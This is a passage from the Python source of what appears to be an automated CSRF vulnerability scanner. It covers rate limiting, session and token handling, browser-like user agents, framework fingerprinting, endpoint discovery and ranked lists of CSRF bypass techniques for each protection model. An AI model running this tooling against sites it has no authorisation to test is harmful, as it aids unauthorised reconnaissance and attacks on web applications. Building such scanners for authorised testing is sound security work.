        self.base_delay    = 1.0 / max(0.1, base_rps)
        self.current_delay = self.base_delay
        self.backoff       = 2.0
        self.max_delay     = 15.0
        self._last         = 0.0
        self._lock         = threading.Lock()

    def wait(self) -> None:
        with self._lock:
            elapsed = time.time() - self._last
            to_wait = self.current_delay - elapsed
            if to_wait > 0:
                time.sleep(to_wait)
            self._last = time.time()

    def throttle(self) -> None:
        with self._lock:
            self.current_delay = min(self.max_delay, self.current_delay * self.backoff)
            warn(f"Rate limit (429) — backoff: {self.current_delay:.1f}s")

    def relax(self) -> None:
        with self._lock:
            if self.current_delay > self.base_delay:
                self.current_delay = max(self.base_delay, self.current_delay * 0.85)


# ═══════════════════════════════════════════════════════════════════════════════
# §9  HTTP CLIENT — Session management + CSRF token rotation
# ═══════════════════════════════════════════════════════════════════════════════

_USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/124 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_5) AppleWebKit/605.1.15 Version/17.4 Safari/605.1.15",
    "Mozilla/5.0 (X11; Linux x86_64; rv:126.0) Gecko/20100101 Firefox/126.0",
]


class CSRFTokenManager:
    """Tracks and rotates CSRF tokens across requests — mirrors LDAPi's CSRFTokenManager."""
    def __init__(self):
        self._tokens: Dict[str, str] = {}
        self._lock   = threading.Lock()

    def update_from_html(self, html: str) -> None:
        if not html: return
        with self._lock:
            for name in ["csrf_token","csrftoken","_csrf","authenticity_token",
                         "csrfmiddlewaretoken","__RequestVerificationToken","_token"]:
                m = re.search(
                    rf'name=["\']?{re.escape(name)}["\']?[^>]*value=["\']([^"\']+)["\']',
                    html, re.I)
                if not m:
                    m = re.search(
                        rf'value=["\']([^"\']+)["\'][^>]*name=["\']?{re.escape(name)}["\']?',
                        html, re.I)
                if m:
                    self._tokens[name] = m.group(1)
            m = re.search(r'meta[^>]+name=["\']csrf-token["\'][^>]*content=["\']([^"\']+)["\']', html, re.I)
            if m: self._tokens["X-CSRF-Token"] = m.group(1)

    def get(self) -> Dict[str, str]:
        with self._lock: return dict(self._tokens)

    def fresh_token_for(self, url: str, session: requests.Session,
                        timeout: int = 10) -> Optional[str]:
        """Fetch a fresh token by re-GETting the page — for token-rotation strategies."""
        try:
            r = session.get(url, timeout=timeout, verify=False, allow_redirects=True)
            self.update_from_html(r.text or "")
            toks = self.get()
            return next(iter(toks.values()), None)
        except Exception:
            return None


class HTTPClient:
    """
    Dual-state HTTP client with CSRF-aware session management.
    Maintains unauth + auth session pools.
    Tracks tokens, handles 429 backoff, prevents destructive actions.
    Mirrors LDAPi's HTTPClient architecture.
    """
    def __init__(self, cfg: ScanConfig, budget: AdaptiveBudgetManager):
        self._cfg    = cfg
        self._budget = budget
        self._rate   = AdaptiveRateController(cfg.rps)
        self._proxy  = {"http": cfg.proxy, "https": cfg.proxy} if cfg.proxy else {}
        self._lock   = threading.Lock()
        self._req_count   = 0
        self._req_lock    = threading.Lock()
        self.csrf_manager = CSRFTokenManager()

        pool_n = min(cfg.threads, 4)
        self._unauth_pool: List[requests.Session] = [self._build_session() for _ in range(pool_n)]
        self._auth_pool:   List[requests.Session] = []
        self._pool_idx     = 0
        self._pool_lock    = threading.Lock()

        for s in self._unauth_pool:
            for n, v in cfg.cookies.items():
                s.cookies.set(n, v)
            for n, v in cfg.extra_headers.items():
                s.headers[n] = v

    def _build_session(self) -> requests.Session:
        s = requests.Session()
        retry = Retry(total=2, backoff_factor=0.5, status_forcelist=[500,502,503,504])
        s.mount("http://",  HTTPAdapter(max_retries=retry))
        s.mount("https://", HTTPAdapter(max_retries=retry))
        s.headers.update({
            "User-Agent":      random.choice(_USER_AGENTS),
            "Accept":          "text/html,application/xhtml+xml,application/json,*/*;q=0.9",
            "Accept-Language": "en-US,en;q=0.9",
            "Accept-Encoding": "gzip, deflate",
            "Connection":      "keep-alive",
        })
        if self._proxy: s.proxies.update(self._proxy)
        s.verify = self._cfg.verify_ssl
        return s

    def authenticate(self) -> bool:
        if not self._cfg.auth_url or not self._cfg.auth_data:
            return False
        info(f"Authenticating: {self._cfg.auth_url}")
        try:
            s    = self._build_session()
            resp = s.post(self._cfg.auth_url, data=self._cfg.auth_data,
                          timeout=self._cfg.timeout, allow_redirects=True)
            cookies = {c.name: c.value for c in resp.cookies}
            if not cookies and resp.status_code not in (200, 302, 201):
                warn(f"Auth may have failed: HTTP {resp.status_code}")
                return False
            pool_n = min(self._cfg.threads, 4)
            self._auth_pool = []
            for _ in range(pool_n):
                ns = self._build_session()
                for n, v in self._cfg.cookies.items(): ns.cookies.set(n, v)
                for n, v in cookies.items():           ns.cookies.set(n, v)
                self._auth_pool.append(ns)
            ok(f"Authenticated — {len(cookies)} cookie(s)")
            return True
        except Exception as exc:
            err(f"Auth error: {exc}")
            return False

    @property
    def auth_available(self) -> bool: return bool(self._auth_pool)

    def _session(self, auth: bool = False) -> requests.Session:
        with self._pool_lock:
            pool = self._auth_pool if (auth and self._auth_pool) else self._unauth_pool
            s    = pool[self._pool_idx % len(pool)]
            self._pool_idx += 1
        return s

    def _send(self, method: str, url: str, auth: bool = False,
              retry_count: int = 0, **kwargs) -> Optional[requests.Response]:
        # SSRF guard
        try:
            tp = urlparse(self._cfg.target)
            rp = urlparse(url)
            if rp.netloc and rp.netloc != tp.netloc:
                ap = urlparse(self._cfg.attacker_origin if "://" in self._cfg.attacker_origin else f"https://{self._cfg.attacker_origin}")
                if rp.netloc != ap.netloc:
                    vprint(f"SSRF guard blocked out-of-scope: {url}")
                    return None
        except Exception:
            pass
        self._rate.wait()
        try:
            s    = self._session(auth)
            resp = s.request(method, url, timeout=self._cfg.timeout,
                             allow_redirects=True, **kwargs)
            if resp.status_code == 429:
                self._rate.throttle()
                if retry_count < 3:
                    return self._send(method, url, auth, retry_count + 1, **kwargs)
            self._rate.relax()
            self.csrf_manager.update_from_html(resp.text or "")
            with self._req_lock: self._req_count += 1
            return resp
        except requests.RequestException as exc:
            vprint(f"HTTP error [{method} {url}]: {exc}")
            return None

    def get(self, url: str, auth: bool = False, pool: str = "tier0",
            params: Optional[Dict] = None) -> Optional[requests.Response]:
        # Fix 2: dispatch to the correct budget pool instead of always using tier0
        acquire = {
            "tier0":     self._budget.acquire_tier0,
            "token":     self._budget.acquire_token,
            "replay":    self._budget.acquire_replay,
            "workflow":  self._budget.acquire_workflow,
            "emergency": self._budget.acquire_emergency,
        }.get(pool, self._budget.acquire_tier0)
        if not acquire(): return None
        return self._send("GET", url, auth=auth, params=params or {})

    def post(self, url: str, data: Optional[Dict] = None,
             json_body: Optional[Any] = None, headers: Optional[Dict] = None,
             auth: bool = False, pool: str = "replay",
             follow_redirects: bool = True) -> Optional[requests.Response]:
        acquire = {
            "tier0": self._budget.acquire_tier0,
            "token": self._budget.acquire_token,
            "replay": self._budget.acquire_replay,
            "workflow": self._budget.acquire_workflow,
            "emergency": self._budget.acquire_emergency,
        }.get(pool, self._budget.acquire_replay)
        if not acquire(): return None
        kw: Dict[str, Any] = {}
        if json_body is not None: kw["json"] = json_body
        elif data is not None:    kw["data"] = data
        if headers: kw["headers"] = headers
        kw["allow_redirects"] = follow_redirects
        return self._send("POST", url, auth=auth, **kw)

    def request(self, method: str, url: str, data: Optional[Dict] = None,
                json_body: Optional[Any] = None, headers: Optional[Dict] = None,
                auth: bool = False, pool: str = "replay") -> Optional[requests.Response]:
        acquire = {
            "tier0": self._budget.acquire_tier0,
            "token": self._budget.acquire_token,
            "replay": self._budget.acquire_replay,
        }.get(pool, self._budget.acquire_replay)
        if not acquire(): return None
        kw: Dict[str, Any] = {}
        if json_body is not None: kw["json"] = json_body
        elif data is not None:    kw["data"] = data
        if headers: kw["headers"] = headers
        return self._send(method, url, auth=auth, **kw)

    @property
    def total_requests(self) -> int:
        with self._req_lock: return self._req_count

    @property
    def session_cookies(self) -> Dict[str, str]:
        try:
            return dict(self._session().cookies)
        except Exception:
            return {}


# ═══════════════════════════════════════════════════════════════════════════════
# §10  PHASE 0 — TARGET INTELLIGENCE
# ═══════════════════════════════════════════════════════════════════════════════

class TargetLivenessChecker:
    """Pre-flight: DNS → TCP → HTTP HEAD. Mirrors LDAPi's TargetLivenessChecker."""
    _TIMEOUT = 4.0

    def __init__(self, cfg: ScanConfig): self._cfg = cfg

    def check(self) -> Dict[str, Any]:
        result = {"live": False, "dns_ok": False, "ip": "", "http_ok": False,
                  "http_status": 0, "confidence": "dead", "reason": ""}
        parsed = urlparse(self._cfg.target)
        host   = parsed.hostname or self._cfg.target
        try:
            ip = socket.gethostbyname(host)
            result["dns_ok"] = True; result["ip"] = ip
        except socket.gaierror as exc:
            result["reason"] = f"DNS failed: {exc}"; return result
        port = parsed.port or (443 if parsed.scheme == "https" else 80)
        try:
            with socket.create_connection((host, port), timeout=self._TIMEOUT):
                pass
            tcp_ok = True
        except OSError:
            tcp_ok = False
        try:
            s    = requests.Session()
            r    = s.head(self._cfg.target, timeout=self._TIMEOUT, verify=False, allow_redirects=True)
            result["http_ok"]     = r.status_code < 500
            result["http_status"] = r.status_code
        except Exception:
            result["http_ok"] = False
        if result["http_ok"]:
            result["live"] = True; result["confidence"] = "high"
        elif tcp_ok:
            result["live"] = True; result["confidence"] = "medium"
        else:
            result["reason"] = "No TCP or HTTP response"
        return result


class FrameworkDetector:
    """Detect backend framework from HTTP response — mirrors LDAPi's FrameworkDetector."""
    _SIGS: List[Tuple[str, str, re.Pattern]] = [
        ("django",  "body",   re.compile(r"csrfmiddlewaretoken|django", re.I)),
        ("rails",   "body",   re.compile(r"authenticity_token|rails", re.I)),
        ("spring",  "header", re.compile(r"X-Application-Context|Spring-Boot|spring-security", re.I)),
        ("spring",  "body",   re.compile(r"org\.springframework|Whitelabel Error", re.I)),
        ("laravel", "body",   re.compile(r"_token|laravel", re.I)),
        ("laravel", "cookie", re.compile(r"XSRF-TOKEN|laravel_session", re.I)),
        ("express", "header", re.compile(r"X-Powered-By:\s*Express", re.I)),
        ("aspnet",  "body",   re.compile(r"__RequestVerificationToken|ASP\.NET", re.I)),
        ("aspnet",  "header", re.compile(r"X-Powered-By:\s*ASP\.NET", re.I)),
        ("flask",   "body",   re.compile(r"Werkzeug|Flask", re.I)),
        ("angular", "cookie", re.compile(r"XSRF-TOKEN", re.I)),
        ("php",     "header", re.compile(r"X-Powered-By:\s*PHP", re.I)),
    ]

    @classmethod
    def detect(cls, resp: requests.Response) -> Tuple[str, int]:
        scores: Dict[str, int] = defaultdict(int)
        hdrs = "\n".join(f"{k}: {v}" for k, v in resp.headers.items())
        body = (resp.text or "")[:5000]
        ckv  = "; ".join(f"{k}={v}" for k, v in resp.cookies.items())
        for fw, src, pat in cls._SIGS:
            tgt = {"header": hdrs, "body": body, "cookie": ckv}.get(src, "")
            if pat.search(tgt):
                scores[fw] += 1
        if not scores: return "generic", 0
        top = max(scores, key=scores.get)
        return top, min(scores[top] * 35, 100)


class CSRFProtectionModelDetector:
    """
    Detects the specific CSRF protection model in use.
    Goes beyond framework detection to determine which bypass techniques to try first.
    """
    _BYPASS_ORDER: Dict[str, List[str]] = {
        ProtectionModel.SYNCHRONISER_TOKEN.value: [
            "random_token", "empty_token", "wrong_session_token",
            "reused_token", "json_csrf", "content_type_text",
        ],
        ProtectionModel.DOUBLE_SUBMIT.value: [
            "cookie_token_mismatch", "json_csrf", "subdomain_cookie",
            "null_origin", "content_type_text",
        ],
        ProtectionModel.SAMESITE_ONLY.value: [
            "navigation_bypass", "null_origin", "subdomain_cookie",
            "subresource_bypass", "json_csrf",
        ],
        ProtectionModel.CUSTOM_HEADER.value: [
            "missing_header", "wrong_header_value",
            "json_csrf", "content_type_text",
        ],
        ProtectionModel.ORIGIN_CHECK.value: [
            "null_origin", "subdomain_origin", "spoofed_origin",
            "no_referer", "json_csrf",
        ],
        ProtectionModel.NO_PROTECTION.value: [
            "direct_forge", "any_origin", "json_csrf",
        ],
    }

    @classmethod
    def detect(cls, resp: requests.Response, token_info: TokenAnalysis,
               cookie_info: List[CookieAnalysis]) -> Tuple[str, List[str]]:
        hdrs = "\n".join(f"{k}: {v}" for k, v in resp.headers.items())
        body = (resp.text or "")[:3000]
        # Fix 4: join cookie NAMES (not samesite values) so XSRF-TOKEN pattern can match
        ckv  = "; ".join(c.name for c in cookie_info)

        if token_info.present:
            # Check if it's double-submit (token also in cookie)
            if re.search(r"XSRF-TOKEN|csrf.*cookie", ckv, re.I):
                model = ProtectionModel.DOUBLE_SUBMIT.value
            elif re.search(r"X-Requested-With|X-CSRF", hdrs, re.I):
                model = ProtectionModel.CUSTOM_HEADER.value
            else:
                model = ProtectionModel.SYNCHRONISER_TOKEN.value
        elif any(c.samesite and c.samesite.lower() in ("strict", "lax") for c in cookie_info):
            model = ProtectionModel.SAMESITE_ONLY.value
        elif re.search(r"Vary.*Origin|Access-Control-Allow-Origin", hdrs, re.I):
            model = ProtectionModel.ORIGIN_CHECK.value
        else:
            model = ProtectionModel.NO_PROTECTION.value

        bypass_order = cls._BYPASS_ORDER.get(model, cls._BYPASS_ORDER[ProtectionModel.NO_PROTECTION.value])
        return model, bypass_order


class NetworkJitterCalibrator:
    """
    Calibrates timing thresholds by measuring network jitter.
    Mirrors LDAPi's NetworkJitterCalibrator.
    Used by the CSRF agent to avoid false-positive timing-based conclusions.
    """
    _SAMPLES = 6

    def __init__(self, cfg: ScanConfig): self._cfg = cfg

    def calibrate(self) -> float:
        times: List[float] = []
        s = requests.Session()
        s.verify = self._cfg.verify_ssl
        if self._cfg.proxy: s.proxies = {"http": self._cfg.proxy, "https": self._cfg.proxy}
        try:
            for _ in range(self._SAMPLES):
                try:
                    r = s.get(self._cfg.target, timeout=min(self._cfg.timeout, 5), allow_redirects=True)
                    times.append(r.elapsed.total_seconds())
                except Exception:
                    pass
                time.sleep(0.05)
        finally:
            s.close()
        if len(times) < 3: return 0.5
        med = statistics.median(times)
        mad = statistics.median([abs(t - med) for t in times])
        jitter = (1.4826 * mad) / max(med, 0.001)
        info(f"  Network jitter calibrated: {jitter:.3f} (median={med*1000:.0f}ms)")
        return jitter


# ═══════════════════════════════════════════════════════════════════════════════
# §10b  SPA / REST API DISCOVERY ENGINE
# ═══════════════════════════════════════════════════════════════════════════════

# Common patterns for API calls in minified JavaScript bundles
_JS_API_RE = re.compile(
    r"""(?:fetch|axios\.(?:get|post|put|patch|delete)|(?:\$|jQuery)\.(?:ajax|post|get))\s*\(
        \s*[`"']([/][^`"'\s)]{2,})[`"']""",
    re.X | re.I,
)
_JS_ROUTE_RE = re.compile(
    r"""(?:path|route|url|endpoint|href)\s*[:=]\s*[`"']([/][a-zA-Z0-9/_\-:{}]+)[`"']""",
    re.I,
)
_JS_API_V_RE = re.compile(r"""/api(?:/v\d+)?/[a-zA-Z0-9/_\-]+""", re.I)

# OpenAPI / Swagger probe locations (ordered by likelihood)
_OPENAPI_PATHS = [
    "/api-docs", "/api-docs/", "/swagger.json", "/swagger/v1/swagger.json",
    "/openapi.json", "/openapi.yaml", "/v1/api-docs", "/v2/api-docs",
    "/v3/api-docs", "/api/swagger.json", "/api/openapi.json",
    "/swagger-ui.html", "/api/docs", "/docs/api.json",
]
# Fallback API base paths to probe when all else fails are now configurable via --rest-probe-paths


class SPADiscoveryEngine:
    """
    Discovers real endpoints from JavaScript-rendered single-page applications.

    Strategy (in priority order):
    1. Detect SPA markers in the root HTML
    2. Fetch all <script src="..."> JS bundles, mine API paths via regex
    3. Probe common OpenAPI/Swagger spec locations
    4. Import all paths from discovered OpenAPI specs
    5. Probe common REST API patterns with HEAD requests
    6. Synthesise Endpoint objects with correct method/risk scoring
    """

    def __init__(self, client: "HTTPClient", cfg: "ScanConfig"):
        self._client = client
        self._cfg    = cfg

    # ── SPA detection ─────────────────────────────────────────────────────

    @staticmethod
    def is_spa(html: str) -> bool:
        markers = (
            r"<app-root", r"ng-app", r"data-reactroot", r'id=["\']root["\']',
            r"__NEXT_DATA__", r"window\.__nuxt__", r"<router-view",
            r"angular\.module", r"ReactDOM\.render", r"createApp\(",
        )
        return any(re.search(m, html, re.I) for m in markers)

    # ── JavaScript bundle mining ──────────────────────────────────────────

    def _get_script_urls(self, base_url: str, html: str) -> List[str]:
        found: List[str] = []
        for m in re.finditer(r'<script[^>]+src=["\']([^"\']+)["\']', html, re.I):
            src = m.group(1)
            if src.startswith("http"):
                found.append(src)
            elif src.startswith("//"):
                found.append("https:" + src)
            else:
                found.append(urljoin(base_url, src))
        return found

    def _mine_js(self, js_url: str) -> Set[str]:
        paths: Set[str] = set()
        try:
            resp = self._client.get(js_url, pool="tier0")
            if resp is None or not resp.text:
                return paths
            text = resp.text
            for m in _JS_API_RE.finditer(text):
                paths.add(m.group(1))
            for m in _JS_ROUTE_RE.finditer(text):
                p = m.group(1)
                if any(kw in p.lower() for kw in
                       ("/api/", "/rest/", "/user", "/account", "/admin",
                        "/order", "/payment", "/auth", "/login", "/register")):
                    paths.add(p)
            for m in _JS_API_V_RE.finditer(text):
                paths.add(m.group(0))
            vprint(f"[SPA] Mined {len(paths)} path(s) from {js_url[:60]}")
        except Exception as exc:
            vprint(f"[SPA] JS mine error {js_url[:50]}: {exc}")
        return paths

    # ── OpenAPI/Swagger import ─────────────────────────────────────────────

    def _probe_openapi(self) -> List[Tuple[str, str]]:
        """Return list of (path, method) from any discovered OpenAPI spec."""
        results: List[Tuple[str, str]] = []
        base = self._cfg.target
        for spec_path in _OPENAPI_PATHS:
            url = base + spec_path
            try:
                resp = self._client.get(url, pool="tier0")
                if resp is None or resp.status_code != 200:
                    continue
                ct = resp.headers.get("Content-Type", "")
                if "json" not in ct and "yaml" not in ct and spec_path.endswith(".html"):
                    # Swagger UI HTML — check for embedded spec URL
                    m = re.search(r'url\s*:\s*["\']([^"\']+\.json)["\']', resp.text or "")
                    if m:
                        spec_url = urljoin(url, m.group(1))
                        resp = self._client.get(spec_url, pool="tier0")
                        if resp is None or resp.status_code != 200:
                            continue
                if "json" in resp.headers.get("Content-Type", "") or resp.text.strip().startswith("{"):
                    try:
                        spec = json.loads(resp.text)
                    except Exception:
                        continue
                    paths = spec.get("paths", {})
                    for api_path, methods in paths.items():
                        for method in methods:
                            if method.upper() in ("GET","POST","PUT","PATCH","DELETE","HEAD","OPTIONS"):
                                results.append((api_path, method.upper()))
                    if results:
                        ok(f"[SPA] OpenAPI spec found at {spec_path} — "
                           f"{len(results)} endpoint(s) imported")
                        return results
            except Exception:
                pass
        return results

    # ── REST probe fallback ───────────────────────────────────────────────

    def _probe_rest_paths(self) -> List[Tuple[str, str]]:
        """Probe common REST paths; return those that respond 2xx/3xx/401/403."""
        alive: List[Tuple[str, str]] = []
        base = self._cfg.target
        for path in self._cfg.rest_probe_paths:
            if not self._budget_ok():
                break
            url = base + path
            try:
                resp = self._client.get(url, pool="tier0")
                if resp is not None and resp.status_code < 500:
                    alive.append((path, "GET"))
                    vprint(f"[SPA] REST probe alive: GET {path} → {resp.status_code}")
            except Exception:
                pass
        return alive

    def _budget_ok(self) -> bool:
        return self._client._budget.acquire_tier0()

    # ── Main discover() ───────────────────────────────────────────────────

    def discover(self, html: str, base_url: str) -> List["Endpoint"]:
        """
        Full SPA discovery pipeline. Returns synthesised Endpoint objects.
        Called from Phase 1 when the crawl yields fewer than MIN_EP meaningful endpoints.
        """
        all_paths: Dict[str, str] = {}  # path → preferred method

        # Step 1: Mine JavaScript bundles
        script_urls = self._get_script_urls(base_url, html)
        info(f"[SPA] Detected SPA — mining {len(script_urls)} JS bundle(s)")
        for js_url in script_urls[:8]:   # cap at 8 bundles
            for p in self._mine_js(js_url):
                all_paths[p] = "POST" if any(
                    kw in p.lower() for kw in
                    ("/login", "/register", "/create", "/update", "/delete",
                     "/change", "/submit", "/order", "/pay", "/basket", "/feedback")
                ) else "GET"

        # Step 2: OpenAPI spec import (overrides JS-mined methods)
        openapi_eps = self._probe_openapi()
        for path, method in openapi_eps:
            all_paths[path] = method

        # Step 3: REST probe fallback if we still have very few endpoints
        if len(all_paths) < 5:
            warn("[SPA] JS mining + OpenAPI found few endpoints — probing common REST paths")
            for path, method in self._probe_rest_paths():
                all_paths.setdefault(path, method)

        # Step 4: Convert to Endpoint objects
        endpoints: List[Endpoint] = []
        seen: Set[str] = set()
        for path, method in all_paths.items():
            url = urljoin(base_url, path) if not path.startswith("http") else path
            # v3.0: assign risk based on URL pattern for proper prioritisation
            _u = url.lower()
            _risk = 30  # base risk for discovered REST endpoints
            if any(k in _u for k in ("login","auth","password","account","signin","signup")):
                _risk = 70
            elif any(k in _u for k in ("admin","transfer","payment","order","billing","charge")):
                _risk = 80
            elif any(k in _u for k in ("user","profile","settings","email","update","change")):
                _risk = 55
            elif any(k in _u for k in ("api","rest","v1","v2","v3","graphql")):
                _risk = 40
            ep = Endpoint(
                url=url,
                method=method,
                params=[],
                source="spa_discovery",
                csrf_risk=_risk,
            )
            if ep.key not in seen:
                seen.add(ep.key)
                endpoints.append(ep)

        ok(f"[SPA] Discovery complete — {len(endpoints)} endpoint(s) found")
        return endpoints


# ═══════════════════════════════════════════════════════════════════════════════
# §11  PHASE 1 — ENDPOINT DISCOVERY
# ═══════════════════════════════════════════════════════════════════════════════


# §v2-H  ADAPTIVE BUDGET MANAGER v2 PATCH
# Adds Mode D (High-Critical), budget rollover, signal-boost emergency
# ═══════════════════════════════════════════════════════════════════════════════

class AdaptiveBudgetManagerV2(AdaptiveBudgetManager):
    """
    v2.0 extension of AdaptiveBudgetManager.
    Adds:
    - Mode D: high_criticality=True → ep_count × 50 (vs × 40 for Mode C)
    - Budget rollover: unused pool tokens carry to REPLAY
    - Signal-boost: high-confidence signal triggers emergency refill
    - Per-endpoint cap: max 40 requests on any single endpoint
    """
    _RATIOS_D = [0.08, 0.12, 0.60, 0.15, 0.05]  # Mode D ratios
    _EP_CAP   = 40  # Max requests per endpoint

    def __init__(self, cfg: "ScanConfig"):
        super().__init__(cfg)
        self._ep_usage:    Dict[str, int] = defaultdict(int)
        self._ep_lock      = threading.Lock()
        self._rollover_done: bool = False

    def select_mode_v2(
        self, ep_count: int, auth_eps: bool, no_protection: bool,
        high_critical: bool = False
    ) -> BudgetMode:
        """Extended mode selection with Mode D for high-criticality targets."""
        if high_critical or (auth_eps and no_protection):
            self._mode = BudgetMode.HIGH_CRITICAL
        elif no_protection or auth_eps:
            self._mode = BudgetMode.HIGH_VALUE
        elif ep_count < 5:
            self._mode = BudgetMode.MINIMAL
        else:
            self._mode = BudgetMode.STANDARD
        return self._mode

    def initialize_v2(self, ep_count: int) -> None:
        """Initialize budget with Mode A/B/C/D support directly, preventing double pool allocation."""
        mk = self._mode.value
        if mk == "D":
            self._total = max(800, ep_count * 50)
            ratios = self._RATIOS_D
        else:
            base = self._TOTALS.get(mk, 300)
            if self._mode == BudgetMode.HIGH_VALUE:
                self._total = max(base, ep_count * 40)
            else:
                self._total = min(base, self._cfg.request_budget)
            ratios = self._RATIOS.get(mk, [0.15, 0.20, 0.45, 0.15, 0.05])

        pool_names = [self.POOL_TIER0, self.POOL_TOKEN, self.POOL_REPLAY,
                      self.POOL_WORKFLOW, self.POOL_EMERGENCY]
        with self._lock:
            effective = max(10, self._total - self._pre_burned)
            for name, ratio in zip(pool_names, ratios):
                alloc = max(3, int(effective * ratio))
                self._pools[name] = alloc
                self._used[name]  = 0

            # Ensure tier0 (baseline) has at least 4 requests per endpoint
            # prevents baseline starvation on large endpoint lists
            min_tier0 = max(ep_count * 4, 40)
            if self._pools[self.POOL_TIER0] < min_tier0:
                deficit = min_tier0 - self._pools[self.POOL_TIER0]
                replay_give = min(deficit, self._pools.get(self.POOL_REPLAY, 0) // 3)
                self._pools[self.POOL_TIER0]  += replay_give
                self._pools[self.POOL_REPLAY] -= replay_give

            self._initialized = True
            if mk == "D":
                info(f"  [BudgetD] HIGH-CRITICAL mode: {effective} effective requests "
                     f"(ep×50={ep_count*50}) replay={self._pools[self.POOL_REPLAY]}")
            else:
                info(f"  Budget initialized: {effective} effective requests "
                     f"({self._pre_burned} pre-burned) "
                     f"tier0={self._pools[self.POOL_TIER0]} "
                     f"token={self._pools[self.POOL_TOKEN]} "
                     f"replay={self._pools[self.POOL_REPLAY]}")

    def rollover_unused(self) -> int:
        """
        Rollover: transfer unused tokens from tier0/token pools into replay.
        Called after discovery + baseline phases complete.
        """
        if not self._initialized or self._rollover_done:
            return 0
        with self._lock:
            transferred = 0
            for pool in [self.POOL_TIER0, self.POOL_TOKEN, self.POOL_WORKFLOW]:
                unused = self._pools.get(pool, 0) - self._used.get(pool, 0)
                if unused > 1:
                    gift = unused // 2  # Give half the unused to replay
                    self._pools[self.POOL_REPLAY] = self._pools.get(self.POOL_REPLAY, 0) + gift
                    self._pools[pool] -= gift
                    transferred += gift
            self._rollover_done = True
        if transferred:
            vprint(f"[BudgetRollover] +{transferred} tokens moved to REPLAY pool")
        return transferred

    def signal_boost(self, signal_score: float) -> int:
        """
        If a high-confidence signal fires (score ≥ 7.0), refill emergency pool.
        Returns number of tokens added.
        """
        if signal_score < 7.0 or not self._initialized:
            return 0
        with self._lock:
            current_emergency = self._pools.get(self.POOL_EMERGENCY, 0)
            max_emergency     = int(self._total * 0.12)  # Cap at 12%
            if current_emergency < max_emergency:
                boost = min(10, max_emergency - current_emergency)
                self._pools[self.POOL_EMERGENCY] += boost
                self._signal_active = True
                vprint(f"[BudgetBoost] signal_score={signal_score:.1f} → +{boost} emergency tokens")
                return boost
        return 0

    def acquire_for_endpoint(self, ep_key: str, pool: str) -> bool:
        """Acquire token with per-endpoint cap enforcement."""
        with self._ep_lock:
            if self._ep_usage.get(ep_key, 0) >= self._EP_CAP:
                vprint(f"[BudgetCap] Endpoint {ep_key[:40]} hit {self._EP_CAP}-req cap")
                return False
        ok_result = self._acquire(pool)
        if ok_result:
            with self._ep_lock:
                self._ep_usage[ep_key] += 1
        return ok_result

class StaticCrawler:
    """
    Crawls target for form-based state-changing endpoints.
    Mirrors LDAPi's StaticCrawler with CSRF-specific form extraction.
    """
    def __init__(self, cfg: ScanConfig, client: HTTPClient):
        self._cfg      = cfg
        self._client   = client
        self._target   = cfg.target.rstrip("/")
        self._seen:    Set[str] = set()
        self._last_html: str = ""   # preserved for SPA detection by _phase1_discovery

    def _normalise(self, url: str) -> Optional[str]:
        try:
            p = urlparse(urljoin(self._target, url))
            if p.scheme not in ("http","https"): return None
            tp = urlparse(self._target)
            if p.netloc.lower() != tp.netloc.lower(): return None
            path = p.path.rstrip("/") or "/"
            if _STATIC_EXT_RE.search(path): return None
            return urlunparse((p.scheme, p.netloc.lower(), path, "","",""))
        except Exception:
            return None

    def _extract_forms(self, base: str, html: str) -> List[Endpoint]:
        eps: List[Endpoint] = []
        if _BS4_OK:
            try:
                soup = BeautifulSoup(html, "html.parser")
                for form in soup.find_all("form"):
                    action = form.get("action","")
                    method = form.get("method","GET").upper()
                    if method not in ("POST","GET","PUT","DELETE"): method = "POST"
                    url    = self._normalise(urljoin(base, action)) or base
                    params = [i.get("name","") for i in form.find_all(["input","select","textarea"]) if i.get("name")]
                    params = [p for p in params if p]
                    if not params: continue
                    csrf_d = {}
                    for inp in form.find_all("input", {"type":"hidden"}):
                        n, v = inp.get("name",""), inp.get("value","")
                        if n: csrf_d[n] = v
                    dflts = {}
                    for inp in form.find_all(["input","select"]):
                        n = inp.get("name","")
                        if n: dflts[n] = inp.get("value","") or ""
                    heur_info = classify_path_heuristics(url, method)
                    is_login = bool(
                        heur_info["is_login"]
                        or any(p.lower() in ("password","pass","pwd") for p in params))
                    is_auth = bool(
                        heur_info["is_auth"]
                        or any(p.lower() in ("password","pass","pwd") for p in params))
                    risk = 40 if is_login else (25 if is_auth else 15)
                    if method in ("POST","PUT","DELETE"): risk += 10
                    eps.append(Endpoint(
                        url=url, method=method, params=params,
                        body_params=dflts, default_data={**csrf_d, **dflts},
                        source="form", is_auth_ep=is_auth, is_login_ep=is_login,
                        csrf_risk=risk,
                    ))
            except Exception:
                pass
        return eps

    def crawl(self) -> List[Endpoint]:
        queue    = [self._target]
        self._seen = {self._target}
        all_eps: List[Endpoint] = []
        pages    = 0
        depth_m: Dict[str, int] = {self._target: 0}

        while queue and pages < self._cfg.crawl_limit:
            url   = queue.pop(0)
            depth = depth_m.get(url, 0)
            if depth > self._cfg.depth: continue
            resp = self._client.get(url)
            if resp is None: continue
            ct = resp.headers.get("Content-Type","")
            if "text/html" not in ct: continue
            html  = resp.text or ""
            pages += 1
            # Preserve root page HTML for SPA detection in _phase1_discovery
            if pages == 1:
                self._last_html = html
            for ep in self._extract_forms(url, html):
                all_eps.append(ep)
            # Queue links
            for m in re.finditer(r'(?:href|action)=["\']([^"\']+)["\']', html, re.I):
                link = self._normalise(urljoin(url, m.group(1)))
                if link and link not in self._seen:
                    self._seen.add(link)
                    depth_m[link] = depth + 1
                    queue.append(link)

        # Note: if crawl found no form endpoints, SPADiscoveryEngine takes over
        # in _phase1_discovery. Do NOT insert fake fallback endpoints here —
        # they waste budget and produce false "0 baselines" results.
        info(f"  Crawl: {pages} pages → {len(all_eps)} form-based endpoint(s)")
        return all_eps


_STATIC_EXT_LOADER_RE = re.compile(
    r'\.(js|css|png|jpg|jpeg|gif|svg|ico|woff|woff2|ttf|map|pdf|zip|mp4|mp3)$', re.I)
_MEDIA_PATH_LOADER_RE = re.compile(
    r'^/(?:img|image|images|media|thumb|upload|cdn|files|public|static|assets|fonts|dist)/', re.I)
_HIGH_RISK_CSRF_RE = re.compile(
    r"password|transfer|payment|account|admin|email|profile|delete|update|change|"
    r"submit|order|checkout|confirm|reset|enable|disable|approve|reject", re.I)


class ExternalEndpointLoader:
    """
    Loads endpoints from JSON file — ported from HELLHOUND CMDinj v5.5.
